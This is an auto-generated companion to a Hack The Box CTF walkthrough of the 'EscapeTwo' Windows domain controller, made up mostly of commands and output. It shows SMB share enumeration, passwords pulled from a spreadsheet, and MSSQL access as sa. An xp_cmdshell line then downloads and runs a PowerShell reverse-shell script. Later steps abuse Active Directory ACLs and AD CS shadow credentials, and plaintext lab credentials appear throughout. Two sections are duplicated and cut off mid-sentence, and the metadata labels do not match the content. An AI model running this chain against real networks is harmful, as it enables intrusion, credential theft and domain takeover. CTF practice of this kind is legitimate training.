# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D8E0231A66A4FD62`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/EscapeTwo/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/EscapeTwo/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon We have gotten the information As is common in real life Windows pentests, you will start this box with credentials for the following account: rose / KxEPkKe6R8su Then we can use this credit ryan:WqSZAF6CysDQbGb3 and winrm to connect the machine evil-winrm -i {target_ip} -u ryan -p WqSZAF6CysDQbGb3 We can use the bloodhound to plan what next 将用户 ryan 设置为用户 ca_svc 的所有者 bloodyAD --host dc01.sequel.htb -d sequel.htb -u ryan -p WqSZAF6CysDQbGb3 set owner ca_svc ryan 为用户 ryan 添加对目标 ca_svc 对象的完全控制权限 dacledit.py -action 'write' -rights 'FullControl' -principal 'ryan' -target 'ca_svc' 'sequel.htb'/'ryan':'WqSZAF6CysDQbGb3' 通过滥用 AD CS 的 Shadow Credentials 功能，以 ca_svc 帐户的身份生成证书凭据，从而进行模拟。 certipy-ad shadow auto -u ryan@sequel.htb -p 'WqSZAF6CysDQbGb3' -dc-ip {target_ip} -ns {target_ip} -target dc01.sequel.htb -account ca_svc 查找域控制器（dc01.sequel.htb）中的可滥用证书模板。 特别是定位具有安全漏洞（如误配置的权限）的证书模板，为后续请求伪

## Concept

1,Recon We have gotten the information As is common in real life Windows pentests, you will start this box with credentials for the following account: rose / KxEPkKe6R8su Then we can use this credit ryan:WqSZAF6CysDQbGb3 and winrm to connect the machine evil-winrm -i {target_ip} -u ryan -p WqSZAF6CysDQbGb3 We can use the bloodhound to plan what next 将用户 ryan 设置为用户 ca_svc 的所有者 bloodyAD --host dc01.sequel.htb -d sequel.htb -u ryan -p WqSZAF6CysDQbGb3 set owner ca_svc ryan 为用户 ryan 添加对目标 ca_svc 对象的完全控制权限 dacledit.py -action 'write' -rights 'FullControl' -principal 'ryan' -target 'ca_svc' 'sequel.htb'/'ryan':'WqSZAF6CysDQbGb3' 通过滥用 AD CS 的 Shadow Credentials 功能，以 ca_svc 帐户的身份生成证书凭据，从而进行模拟。 certipy-ad shadow auto -u ryan@sequel.htb -p 'WqSZAF6CysDQbGb3' -dc-ip {target_ip} -ns {target_ip} -target dc01.sequel.htb -account ca_svc 查找域控制器（dc01.sequel.htb）中的可滥用证书模板。 特别是定位具有安全漏洞（如误配置的权限）的证书模板，为后续请求伪

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

smbclient, impacket, bloodhound, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-01-12 12:09:34Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-01-12T12:11:08+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.sequel.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1::, DNS:DC01.sequel.htb
| Not valid before: 2024-06-08T17:35:00
|_Not valid after:  2025-06-08T17:35:00
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-01-12T12:11:08+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.sequel.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1::, DNS:DC01.sequel.htb
| Not valid before: 2024-06-08T17:35:00
|_Not valid

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -L {target_ip} -U rose -p KxEPkKe6R8su
Password for [WORKGROUP\rose]:

        Sharename       Type      Comment
        ---------       ----      -------
        Accounting Department Disk
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        SYSVOL          Disk      Logon server share
        Users           Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

smbmap

[+] IP: {target_ip}:445 Name: {target_ip}               Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        Accounting Department                                   READ ONLY
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        IPC$                                                    READ ONLY       Remote IPC
        NETLOGON                                                READ ONLY       Logon server share
        SYSVOL                                                  READ ONLY       Logon server share
        Users                                                   READ ONLY
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
smbclient //{target_ip}/"Accounting Department" -U rose -p KxEPkKe6R8su
Password for [WORKGROUP\rose]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Jun  9 06:52:21 2024
  ..                                  D        0  Sun Jun  9 06:52:21 2024
  accounting_2024.xlsx                A    10217  Sun Jun  9 06:14:49 2024
  accounts.xlsx                       A     6780  Sun Jun  9 06:52:07 2024

                6367231 blocks of size 4096. 924765 blocks available

unzip accounts.xlsx -d accounts_extracted
and we can find something interesting from /accounts_extracted/xl

cat sharedStrings.xml

First NameLast NameEmailUsernamePasswordAngelaMartinangela@sequel.htbangela0fwz7Q4mSpurIt99OscarMartinezoscar@sequel.htboscar86LxLBMgEWaKUnBGKevinMalonekevin@sequel.htbkevinMd9Wlq1E5bZnVDVoNULLsa@sequel.htbsaMSSQLP@ssw0rd!
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** mssqlclient.py -p 1433 sa@sequel.htb -dc-ip {target_ip}
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

Password:
[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server (150 7208) 
[!] Press help for extra shell commands
SQL (sa  dbo@master)> help

    lcd {path}                 - changes the current local directory to {path}
    exit                       - terminates the server process (and this session)
    enable_xp_cmdshell         - you know what it means
    disable_xp_cmdshell        - you know what it means
    enum_db                    - enum databases
    enum_links                 - enum linked servers
    enum_impersonate           - check logins that can be impersonated
    enum_logins                - enum login users
    enum_users                 - enum current db users
    enum_owner

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
enable xp cmdshell

use nishang (or whatever you come up with)
EXEC xp_cmdshell 'powershell -NoProfile -ExecutionPolicy Bypass -Command "& {IEX(New-Object Net.WebClient).DownloadString(''http://{target_ip}:8000/Invoke-PowerShellTcp.ps1'')}"'

Then we get the shell as sequel\sql_svc

And From C:\Users\ we found another user ryan

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** PS C:\SQL2019\ExpressAdv_ENU> cat sql-Configuration.INI
[OPTIONS]
ACTION="Install"
QUIET="True"
FEATURES=SQL
INSTANCENAME="SQLEXPRESS"
INSTANCEID="SQLEXPRESS"
RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS"
AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE"
AGTSVCSTARTUPTYPE="Manual"
COMMFABRICPORT="0"
COMMFABRICNETWORKLEVEL=""0"
COMMFABRICENCRYPTION="0"
MATRIXCMBRICKCOMMPORT="0"
SQLSVCSTARTUPTYPE="Automatic"
FILESTREAMLEVEL="0"
ENABLERANU="False" 
SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS"
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SQLSYSADMINACCOUNTS="SEQUEL\Administrator"
SECURITYMODE="SQL"
SAPWD="MSSQLP@ssw0rd!"
ADDCURRENTUSERASSQLADMIN="False"
TCPENABLED="1"
NPENABLED="1"
BROWSERSVCSTARTUPTYPE="Automatic"
IAcceptSQLServerLicenseTerms=True

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/EscapeTwo/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/EscapeTwo/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
